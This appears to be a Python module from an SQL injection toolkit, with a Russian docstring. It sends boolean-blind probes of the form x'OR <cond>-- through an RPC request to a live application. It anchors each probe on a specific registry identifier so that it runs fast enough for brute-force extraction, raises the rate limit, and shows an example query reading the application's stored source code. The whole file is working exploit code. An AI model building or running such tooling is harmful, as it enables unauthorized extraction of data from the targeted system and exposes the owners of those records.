"""Быстрый слой проб: условие с якорем по строке реестра.

Обычная форма инъекции — `x'OR <cond>--` — заставляет план приложения
обходить таблицу целиком: ложная проба стоит ~2 с (полный просмотр
10,6 млн строк), и перебор становится невозможным.

Якорь `AND UNP='100682474'` переводит ветвь OR на индексную выборку
одной строки: ложная проба стоит 0,47 с, истинная — 0,31 с. Условие
должно оставаться короче лимита поля (100 Б) вместе с якорем, поэтому
длинные условия откатываются на обычную форму.

    from fast import truth
    truth("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=520 AND INSTR(TEXT,'UNP')!=0)")
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
ANCHOR = "UNP='100682474'"

inventory.GATE.rate = 600.0


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def _raw(cond):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    frame = build_frame('Тест Тест Тест', value)
    st, data, _ = session_request(frame, timeout=60)
    return st == 200 and b'//OK[' in data


def truth(cond, anchored=True, attempts=2):
    """Истина/ложь по условию внешнего запроса.

    При anchored=True условие дополняется якорем по строке реестра —
    запрос идёт по индексу вместо полного просмотра.
    """
    if anchored:
        fast_cond = "(%s) AND %s" % (cond, ANCHOR)
        if payload_len(fast_cond) <= LIMIT:
            cond = fast_cond
    last = None
    for _ in range(attempts):
        try:
            last = _raw(cond)
            return last
        except Exception:  # noqa: BLE001 — повтор при сбое канала
            continue
    return last
